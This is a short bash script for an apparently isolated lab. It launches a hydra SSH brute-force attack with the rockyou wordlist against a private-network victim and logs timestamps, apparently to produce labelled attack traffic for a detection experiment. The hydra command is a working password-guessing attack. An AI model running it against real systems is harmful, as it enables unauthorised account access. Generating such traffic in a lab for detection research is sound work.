#!/bin/bash
# S2 — SSH brute-force (ATTACKER, lab cach ly).
set -e
VICTIM="${1:-192.168.207.199}"
USER="${2:-demo_target}"
WORDLIST="${3:-/usr/share/wordlists/rockyou.txt}"
echo "=== S2 SSH brute-force -> $VICTIM:22 user=$USER ==="
echo "NOTE: tat background_traffic truoc khi chay. Can du 2000 phien SSH cho mot cua so."
echo "START $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
hydra -l "$USER" -P "$WORDLIST" -t 4 -V -f ssh://"$VICTIM" || true
echo "END   $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
